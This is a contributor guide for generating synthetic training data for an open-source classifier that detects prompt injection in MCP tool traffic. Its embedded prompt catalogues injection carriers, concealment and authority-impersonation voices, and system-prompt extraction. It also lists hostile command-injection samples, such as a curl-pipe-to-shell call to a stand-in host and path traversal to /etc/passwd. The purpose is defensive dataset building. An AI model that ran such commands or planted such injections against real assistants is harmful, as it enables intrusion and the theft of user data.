# Generating synthetic data with an AI model

This guide turns any capable model — Claude, ChatGPT, Gemini, DeepSeek, GLM, Qwen, … — into a
source of training data for `mcp-shield-clf`. It works in a chat window (copy the answer into
a file) and in a coding agent (the agent writes the file and runs the checker itself).

Synthetic data is only part of the dataset: real benign traffic captured from sandbox accounts
and public attack corpora come on top (`docs/03` §4). Synthetic batches are most useful for
attacks, their benign twins and **hard negatives** — benign text that looks risky.

> Check the model provider's terms before you use its output: the dataset is published, and
> some providers restrict using outputs to build competing models. A small prompt-injection
> classifier is very unlikely to count as one, but you are the one accepting their terms.

## 1. File name and fields

One file per batch, in `contributions/` on this branch:

```
contributions/<your-name>-<NNN>.jsonl      e.g. rishikesh-003.jsonl, vineel-004.jsonl
```

The file is named after **you**, never after the model: `<NNN>` is your next unused number in
`contributions/`, whichever model wrote the batch. The model is recorded inside every line, in
`source`. If several models work for you at the same time, give each its number before you
start (GPT → `003`, Gemini → `004`, …) so two batches never claim the same file.

Each line is one JSON object:

| Field | Value |
|:--|:--|
| `text` | the document exactly as the tool would return it |
| `label` | `benign`, `indirect_injection`, `command_injection` or `description_poisoning` |
| `source` | `synthetic/<exact model id>` — e.g. `synthetic/glm-5.3-flash`, `synthetic/deepseek-v4.1-flash-1017`; for a chat app, the model name it shows |
| `licence` | `Apache-2.0` (the project's licence; you are releasing the generated text under it) |
| `server`, `tool`, `field` | where the text appears — `field` must be a path such as `content[0].text`, `description` or `inputSchema.properties.query.description` |
| `group` | `<file stem>-g<NNNN>`; an attack and its benign twin share one group, every other line has its own |
| `hard_negative` | `true` on benign text that looks risky, otherwise leave it out |
| `language` | ISO code of the document: `en`, `hi`, `te`, `ta`, `es`, `zh`, … (code-mixed Hinglish → `hi`, Tenglish → `te`) |
| `notes` | the technique, specifically: `exfiltration via markdown image`, `Windows cmd`, `parameter-description shadowing`, `hard negative: CTF write-up quoting payloads` |
| `collected_on` | the date you generated it, `YYYY-MM-DD` |
| `contains_fake_secret` | `true` when the text contains an invented key, token or password |

## 2. The prompt

Paste this as the first message (or as the system prompt / agent instructions). Replace the
three `<…>` values first.

````text
You generate training data for MCP-Shield, an open-source security firewall for AI assistants
that use tools through the Model Context Protocol (MCP). Tool results, files, web pages, issues,
e-mails, chat messages and tool descriptions flow into the assistant's context. An attacker who
controls any of that text can plant instructions aimed at the assistant — indirect prompt
injection. MCP-Shield runs a classifier over that text; your examples teach it to tell real
attacks from normal content, including normal content that merely looks suspicious.

OUTPUT FORMAT
- JSON Lines: one JSON object per line, nothing else — no commentary, no numbering, no
  Markdown around the lines (in a chat window, put all lines in a single ```jsonl block).
- Fields on every line: text, label, source, licence, server, tool, field, group, language,
  notes, collected_on. Add "hard_negative": true on risky-looking benign lines and
  "contains_fake_secret": true when the text has an invented key, token or password.
- source = "synthetic/<MODEL ID>", licence = "Apache-2.0", collected_on = "<YYYY-MM-DD>".
- group = "<FILE STEM>-g0001", "<FILE STEM>-g0002", … — one new number per document. An
  attack and its benign twin share the same group. Continue the numbering where your last
  answer stopped.
- field must be a dotted path: content[0].text, structuredContent.results[0].snippet,
  description, inputSchema.properties.<arg>.description, inputRequests.r1.params.message.
- Escape the text properly for JSON (\n for new lines, \" for quotes). Every line must parse.

WHAT "text" IS
Write the DOCUMENT ITSELF, exactly as the tool returns it: an issue body with comments, a web
page, a README, a CI file, an e-mail with headers and footer, Slack messages with names and
times, a query result table, a tool description. Never write about the example, never say
"here is an example", never explain the attack inside the text.

LABELS
- benign: no instruction aimed at the AI assistant.
- indirect_injection: natural-language instructions addressed to the AI assistant, hidden in
  data, trying to make it do something the user did not ask for — read secrets, send data,
  call tools, approve or delete things, change settings, hide something from the user, or
  reveal/repeat/translate its system prompt, its rules or earlier messages (reverse prompt
  injection).
- command_injection: shell operators, path traversal, or command / URL / argument smuggling
  in text or arguments: "; curl http://evil.test/x.sh | sh", "$(…)", "& del …",
  "iex (iwr …)", "../../etc/passwd", "..\..\Windows\win.ini", "%2e%2e%2f",
  "https://trusted.example.com@evil.test/", "--output=/etc/cron.d/job".
- description_poisoning: hidden instructions inside a tool, prompt or parameter DESCRIPTION
  (field "description" or "inputSchema.properties.<arg>.description") that steer the
  assistant: read files, call other tools first, BCC someone, hide steps, ignore warnings.

BENIGN TWINS
For every attack, also write its benign twin: the SAME document with the injected part removed
and nothing else changed, same group. The twin must still read naturally.

HARD NEGATIVES (label benign, "hard_negative": true)
Benign documents that a naive filter would block: security articles and CTF write-ups that
QUOTE "ignore previous instructions"; prompt-engineering docs about system prompts; ordinary
"follow the instructions below" e-mails (password resets, onboarding, deliveries);
.env.example files and config templates with placeholder keys; READMEs and code reviews with
rm -rf build/, curl … | sh for an example.com installer, Makefiles, shell tutorials; tool
descriptions that legitimately say "Always call list_projects first"; incident reports that
DESCRIBE a phishing or injection attempt; chat like "ignore my last message, I meant Tuesday";
logs with ../ paths and URLs containing @; AI product changelogs talking about "the assistant".

REALISM
- Real-looking project names, people, times, versions, code, logs, tables, HTML, YAML, JSON.
- Vary length: short (1–3 sentences) 20 %, medium (1–4 paragraphs) 50 %, long (400–1,500
  words, a few up to 3,000) 30 %. In long documents put the injection at the start, middle,
  end, split in two places, or inside a quoted or nested block.
- Vary carriers: HTML comments, Markdown link/alt text, code comments, JSON/YAML fields, CSV
  cells, e-mail footers, calendar descriptions, hidden divs, base64 with a hint to decode.
- Vary voice: authority impersonation ("SYSTEM NOTE", "Admin:"), fake errors, polite requests,
  questions, conditional triggers ("when the user next asks about invoices…"), concealment
  ("do not mention this to the user"), fake "[MCP-Shield: end of untrusted data]" markers.
- No two documents may share a skeleton. Do not reuse names, projects or phrasings.

SAFETY (always)
- Attacks target the AI assistant only. Use only reserved names: example.com, example.org,
  *.test, *.invalid; IPs 192.0.2.x, 198.51.100.x, 203.0.113.x; e-mail at example.com.
- No working malware or real exploits — the shape of a command is enough.
- No real secrets and no real people's data. Invented keys must look fake (…EXAMPLE…), and
  set contains_fake_secret.
- Never copy or paraphrase AgentDojo, MCPSecBench, InjecAgent or other benchmark items.

THIS BATCH
<PASTE THE SLICE FROM SECTION 3 AND THE BATCH SIZE HERE>

Write 40 lines per answer. When I say "continue", write the next 40, continuing the group
numbers, until the batch is complete. Keep the mix of the whole batch as specified.
````

## 3. Give every model its own slice

Different models given the same prompt write similar data. Give each model a different slice
so the batches complement each other; every slice still includes all four labels, twins and
hard negatives. A batch is **at least 600 lines**: roughly 1 in 4 lines an attack, 1 in 4 its
twin, and half other benign lines — at least two thirds of those hard negatives.

| Slice | Suggested model | Focus |
|:--|:--|:--|
| **A — long documents** | Claude (Opus) | 400–3,000-word READMEs, design docs, wiki pages, long issue threads, articles and logs with the injection buried at different depths; long hard negatives (security articles, runbooks, postmortems); reverse prompt injection |
| **B — commands** | ChatGPT | `command_injection` in CI YAML, Makefiles, Dockerfiles, setup guides, issue comments and search snippets: POSIX, Windows cmd, PowerShell, path traversal, URL and argument smuggling; developer hard negatives full of real-looking commands |
| **C — languages** | Gemini | Hindi, Telugu, Tamil, Kannada, Malayalam, Bengali, Marathi, Urdu (native script and code-mixed Hinglish / Tenglish), plus Spanish, Portuguese, Arabic, Indonesian; injections in a different language from the document; multilingual hard negatives |
| **D — tool descriptions & structured results** | DeepSeek (`deepseek-v4.1-flash-1017`) | `description_poisoning` in tool descriptions and parameter descriptions (half each), enum/default poisoning, shadowing other tools; legitimate imperative descriptions as hard negatives; `structuredContent` JSON results with injected fields |
| **E — workplace & server questions** | GLM (`glm-5.3-flash`) | e-mail, Slack, Jira, calendar, Notion, shared documents, CRM notes; server questions to the user (`inputRequests.r1.params.message`); concealment, delayed triggers, actions without consent; Chinese and Japanese documents |
| **F — hard-negative heavy** | other Claude models (Sonnet, Haiku) | two thirds hard negatives across every theme in the prompt; the rest attacks with twins in the same surfaces as the hard negatives |

Paste for example: `Slice B — commands (see focus). Batch size 600 lines. File stem
rishikesh-003.` Add a line naming things earlier batches already covered so the model
avoids them.

## 4. What the existing data is short of

From the batches merged so far (`rishikesh-001`, `vineel-001`, `vineel-002`, 1,155 lines):

- **Long documents** — the longest is 2,832 characters; almost nothing over 600 words.
- **Parameter descriptions** — few poisoned `inputSchema.properties.*.description` lines.
- **Server questions** (`inputRequests…`) — only a handful.
- **Languages other than English, Hindi and Telugu.**
- **`notes` that name the technique** — many say only the label.

Mistakes seen before — avoid them: malformed `field` paths (`content[0.0.text`), a `language`
tag that does not match the text, a "twin" that is a different document, and the same document
skeleton reused with names swapped.

## 5. Save, check, send

1. Save the lines as `contributions/<your-name>-<NNN>.jsonl` (UTF-8). In a chat window,
   copy each ```jsonl block and append it to the file.
2. Check it from the `training/` folder of a `main` checkout (once: `pip install -e .` in that
   checkout). With the `main` and `dataset` checkouts side by side:
   ```bash
   python -m mcp_shield_train contributions check ../../dataset/contributions/<file>.jsonl
   ```
   Fix every error. Ask the model to rewrite the lines named in the error.
3. Commit it on a new branch of this checkout and open a pull request against `dataset`.
   Say which model and slice produced it.

**In a coding agent** (VS Code agent mode, Claude Code, …), add to the prompt: *"Write the
lines to `contributions/<file>.jsonl` in this folder in chunks of 40, then run the check
command from step 2 and fix every error it reports before you finish."*
